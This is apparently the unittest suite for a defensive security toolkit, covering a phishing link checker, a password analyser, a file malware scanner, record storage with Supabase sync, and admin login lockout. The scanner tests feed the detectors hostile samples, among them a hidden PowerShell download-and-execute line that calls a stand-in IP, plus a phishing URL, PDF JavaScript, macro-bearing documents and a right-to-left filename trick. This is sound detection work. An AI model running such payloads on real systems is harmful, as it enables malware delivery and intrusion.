"""Run with:  python -m unittest discover tests"""
import http.server
import os
import sys
import tempfile
import threading
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ["FORENSIC_NO_DNS"] = "1"

from services import admin_auth, config, db, supabase_sync  # noqa: E402
from tools import link_checker as lc  # noqa: E402
from tools import malware_scanner as ms  # noqa: E402
from tools import password_checker as pc  # noqa: E402


class _Redirector(http.server.BaseHTTPRequestHandler):
    def do_HEAD(self):
        if self.path == "/short":
            self.send_response(302); self.send_header("Location", "/mid")
        elif self.path == "/mid":
            self.send_response(301); self.send_header("Location", "/final")
        elif self.path == "/dl":
            self.send_response(200); self.send_header("Content-Disposition", "attachment; filename=a.exe")
        else:
            self.send_response(200)
        self.end_headers()

    do_GET = do_HEAD

    def log_message(self, *a):
        pass


class LinkTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = http.server.HTTPServer(("127.0.0.1", 0), _Redirector)
        cls.port = cls.srv.server_address[1]
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def test_redirect_chain_followed(self):
        r = lc.check_link(f"http://127.0.0.1:{self.port}/short", allow_private=True)
        self.assertEqual([h["status"] for h in r["chain"]], [302, 301, 200])
        self.assertTrue(r["final_url"].endswith("/final"))
        self.assertTrue(r["reached"])

    def test_private_addresses_blocked_by_default(self):
        r = lc.check_link(f"http://127.0.0.1:{self.port}/short")
        self.assertTrue(any("private" in h["note"] for h in r["chain"]))
        self.assertEqual(len(r["chain"]), 1)

    def test_download_detected(self):
        r = lc.check_link(f"http://127.0.0.1:{self.port}/dl", allow_private=True)
        self.assertTrue(any("download a file" in s["text"] for s in r["signals"]))

    def test_phishing_link_is_dangerous(self):
        r = lc.check_link("http://paypal-secure-login.verify-account.xyz/signin", expand=False)
        self.assertEqual(r["level"], "High")
        self.assertTrue(any("paypal" in s["text"].lower() for s in r["signals"]))

    def test_real_brand_domain_not_flagged_as_impersonation(self):
        r = lc.check_link("https://www.paypal.com/signin", expand=False)
        self.assertFalse(any("NOT the real" in s["text"] for s in r["signals"]))

    def test_shortener_and_ip_and_at(self):
        self.assertTrue(lc.check_link("https://bit.ly/abc", expand=False)["is_shortener"])
        r = lc.check_link("http://192.168.1.5:8080/a@b", expand=False)
        self.assertTrue(any("raw number" in s["text"] for s in r["signals"]))

    def test_bad_input(self):
        for bad in ("", "javascript:alert(1)", "http://"):
            with self.assertRaises(ValueError):
                lc.check_link(bad, expand=False)

    def test_registrable(self):
        self.assertEqual(lc.registrable("a.b.example.co.uk"), "example.co.uk")
        self.assertEqual(lc.registrable("login.paypal.com"), "paypal.com")


class PasswordTests(unittest.TestCase):
    def test_levels(self):
        self.assertEqual(pc.analyze_password("123456")["label"], "Very weak")
        self.assertEqual(pc.analyze_password("Password123!")["label"], "Very weak")
        self.assertIn(pc.analyze_password("xK9#mQ2$vL7@pW4n")["label"], ("Strong", "Very strong"))

    def test_pattern_penalty(self):
        self.assertLess(pc.analyze_password("aaaaaaaaaaaa")["entropy_bits"], pc.analyze_password("aqzmwxcklpsd")["entropy_bits"])

    def test_breach_check_uses_callback(self):
        r = pc.analyze_password("xK9#mQ2$vL7@pW4n", check_breach=True, _breach_fn=lambda p: 5000)
        self.assertEqual(r["score"], 0)
        self.assertIn("5,000", " ".join(r["bad"]))
        r = pc.analyze_password("xK9#mQ2$vL7@pW4n", check_breach=True, _breach_fn=lambda p: None)
        self.assertIsNone(r["breached"])

    def test_generated_password_is_strong(self):
        for _ in range(5):
            pw = pc.generate_password(16)
            self.assertEqual(len(pw), 16)
            self.assertGreaterEqual(pc.analyze_password(pw)["score"], 3)

    def test_empty(self):
        with self.assertRaises(ValueError):
            pc.analyze_password("")


def _fake_pe(sections, payload=b""):
    """Smallest PE-looking blob: DOS header + PE header + section table."""
    e = 0x80
    data = bytearray(0x400)
    data[:2] = b"MZ"
    data[0x3C:0x40] = e.to_bytes(4, "little")
    data[e:e + 4] = b"PE\0\0"
    data[e + 6:e + 8] = len(sections).to_bytes(2, "little")
    data[e + 20:e + 22] = (0xE0).to_bytes(2, "little")
    off = e + 24 + 0xE0
    for i, (name, size, ptr) in enumerate(sections):
        o = off + 40 * i
        data[o:o + len(name)] = name
        data[o + 16:o + 20] = size.to_bytes(4, "little")
        data[o + 20:o + 24] = ptr.to_bytes(4, "little")
    return bytes(data) + payload


class MalwareTests(unittest.TestCase):
    def scan(self, data, name):
        return ms.scan_bytes(data, name, signature_fn=lambda d: None)

    def test_eicar(self):
        r = self.scan(ms.EICAR, "t.txt")
        self.assertEqual(r["level"], "High")
        self.assertIn("EICAR", r["signals"][0]["text"])

    def test_clean_text(self):
        r = self.scan(b"just some notes", "notes.txt")
        self.assertEqual(r["level"], "Low")
        self.assertEqual(r["type"], "text")

    def test_disguised_exe(self):
        r = self.scan(_fake_pe([(b".text", 0, 0)]), "holiday.jpg")
        self.assertEqual(r["level"], "High")
        self.assertTrue(any("Disguised" in s["text"] for s in r["signals"]))

    def test_double_extension(self):
        r = self.scan(_fake_pe([(b".text", 0, 0)]), "invoice.pdf.exe")
        self.assertTrue(any("Double extension" in s["text"] for s in r["signals"]))

    def test_packed_pe(self):
        import os as _os
        blob = _os.urandom(8192)
        r = self.scan(_fake_pe([(b"UPX0", 8192, 0x400)], blob), "setup.exe")
        texts = " ".join(s["text"] for s in r["signals"])
        self.assertIn("encrypted or compressed", texts)
        self.assertIn("packer", texts)

    def test_injection_apis(self):
        r = self.scan(_fake_pe([(b".text", 0, 0)], b"WriteProcessMemory CreateRemoteThread"), "tool.exe")
        self.assertTrue(any("injects code" in s["text"] for s in r["signals"]))

    def test_powershell_script(self):
        script = b"powershell -w hidden -enc " + b"QUJD" * 20 + b"\nIEX (New-Object Net.WebClient).DownloadString('http://1.2.3.4/x')"
        r = self.scan(script, "run.ps1")
        self.assertEqual(r["level"], "High")

    def test_pdf_javascript(self):
        r = self.scan(b"%PDF-1.4\n/OpenAction << /S /JavaScript /JS (app.alert(1)) >>", "a.pdf")
        self.assertEqual(r["level"], "Medium")

    def test_zip_with_exe_and_encryption_flag(self):
        import io, zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("readme.txt", "hi")
            z.writestr("payload.exe", "MZ")
        r = self.scan(buf.getvalue(), "files.zip")
        self.assertTrue(any("program/script files" in s["text"] for s in r["signals"]))

    def test_docx_with_macro_is_flagged(self):
        import io, zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("[Content_Types].xml", "<x/>")
            z.writestr("word/document.xml", "<x/>")
            z.writestr("word/vbaProject.bin", "x")
        r = self.scan(buf.getvalue(), "cv.docx")
        self.assertEqual(r["type"], "office_xml")
        self.assertTrue(any("should NOT have" in s["text"] for s in r["signals"]))

    def test_rlo_filename(self):
        r = self.scan(b"x", "report\u202efdp.exe")
        self.assertTrue(any("right-to-left" in s["text"] for s in r["signals"]))

    def test_hashes(self):
        r = self.scan(b"abc", "a.txt")
        self.assertEqual(r["md5"], "900150983cd24fb0d6963f7d28e17f72")


class StorageTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        db.configure(os.path.join(self.tmp, "t.db"))

    def test_save_list_delete_stats(self):
        with mock.patch.object(supabase_sync, "configured", return_value=False):
            a = db.save_record("link_check", "A", "High", 80, "bad", {"x": 1})
            db.save_record("password_check", "B", "Low", 0, "ok", {"y": 2})
        rows, total = db.list_records(kind="link_check")
        self.assertEqual((total, rows[0]["id"]), (1, a))
        self.assertEqual(db.get_record(a)["payload"], {"x": 1})
        self.assertEqual(db.list_records(q="ok")[1], 1)
        s = db.stats()
        self.assertEqual((s["total"], s["unsynced"], s["by_risk"]["High"]), (2, 2, 1))
        self.assertTrue(db.delete_record(a))
        self.assertIsNone(db.get_record(a))

    def test_forensic_report_saved_with_level(self):
        rep = {"meta": {"hostname": "PC"}, "summary": {"high_risk_count": 1, "medium_risk_count": 2, "total_events": 50},
               "executive_summary": {"overall_threat_status": "Suspicious"}}
        with mock.patch.object(supabase_sync, "configured", return_value=False):
            rid = db.save_forensic_report(rep)
        r = db.get_record(rid)
        self.assertEqual((r["kind"], r["risk_level"]), ("forensic_scan", "High"))

    def test_supabase_sync_marks_records(self):
        with mock.patch.object(supabase_sync, "configured", return_value=False):
            rid = db.save_record("link_check", "A", "Low", 0, "s", {})
        calls = []
        def fake(method, path, body=None, extra=None, timeout=15):
            calls.append((method, path, body)); return 201, None
        with mock.patch.object(supabase_sync, "configured", return_value=True), \
             mock.patch.object(supabase_sync, "_request", fake):
            res = supabase_sync.sync_pending()
        self.assertEqual(res["pushed"], 1)
        self.assertEqual(db.get_record(rid)["synced"], 1)
        self.assertEqual(calls[0][2][0]["id"], rid)

    def test_supabase_failure_keeps_record_unsynced(self):
        with mock.patch.object(supabase_sync, "configured", return_value=False):
            rid = db.save_record("link_check", "A", "Low", 0, "s", {})
        with mock.patch.object(supabase_sync, "configured", return_value=True), \
             mock.patch.object(supabase_sync, "_request", return_value=(404, {"message": "no table"})):
            res = supabase_sync.sync_pending()
        self.assertEqual(res["failed"], 1)
        self.assertEqual(db.get_record(rid)["synced"], 0)

    def test_supabase_url_validation(self):
        self.assertEqual(supabase_sync.normalize_url("https://abc.supabase.co/rest/v1/"), "https://abc.supabase.co")
        with self.assertRaises(ValueError):
            supabase_sync.normalize_url("http://evil.example")


class FakeSupabase(http.server.BaseHTTPRequestHandler):
    seen = []

    def do_POST(self):
        body = self.rfile.read(int(self.headers["Content-Length"]))
        FakeSupabase.seen.append((self.path, dict(self.headers), body))
        self.send_response(201); self.end_headers()

    def do_GET(self):
        self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers()
        self.wfile.write(b"[]")

    def log_message(self, *a):
        pass


class SupabaseHttpTests(unittest.TestCase):
    def test_real_http_roundtrip(self):
        import json
        srv = http.server.HTTPServer(("127.0.0.1", 0), FakeSupabase)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        tmp = tempfile.mkdtemp(); db.configure(os.path.join(tmp, "s.db"))
        env = {"SUPABASE_URL": f"http://127.0.0.1:{srv.server_address[1]}", "SUPABASE_SERVICE_KEY": "sb_secret_" + "x" * 30}
        with mock.patch.dict(os.environ, env):
            rid = db.save_record("link_check", "A", "High", 70, "s", {"k": 1}, sync=False)
            self.assertTrue(supabase_sync.status()["table_ok"])
            res = supabase_sync.sync_pending()
        srv.shutdown()
        self.assertEqual(res["pushed"], 1)
        path, headers, body = FakeSupabase.seen[0]
        headers = {k.lower(): v for k, v in headers.items()}
        self.assertIn("/rest/v1/scan_records?on_conflict=id", path)
        self.assertEqual(headers["apikey"], env["SUPABASE_SERVICE_KEY"])
        self.assertNotIn("authorization", headers)  # sb_secret_ keys are not JWTs
        self.assertEqual(json.loads(body)[0]["id"], rid)
        self.assertEqual(db.get_record(rid)["synced"], 1)


class AdminAuthTests(unittest.TestCase):
    def test_login_flow_and_lockout(self):
        with mock.patch.object(config, "get", side_effect=lambda n, d="": "s3cret" if n == "ADMIN_PASSWORD" else d):
            tok, _ = admin_auth.login("s3cret", "ip1")
            self.assertTrue(admin_auth.verify(tok))
            admin_auth.logout(tok)
            self.assertFalse(admin_auth.verify(tok))
            for _ in range(5):
                self.assertIsNone(admin_auth.login("nope", "ip2")[0])
            tok, msg = admin_auth.login("s3cret", "ip2")
            self.assertIsNone(tok)
            self.assertIn("Too many", msg)


if __name__ == "__main__":
    unittest.main()
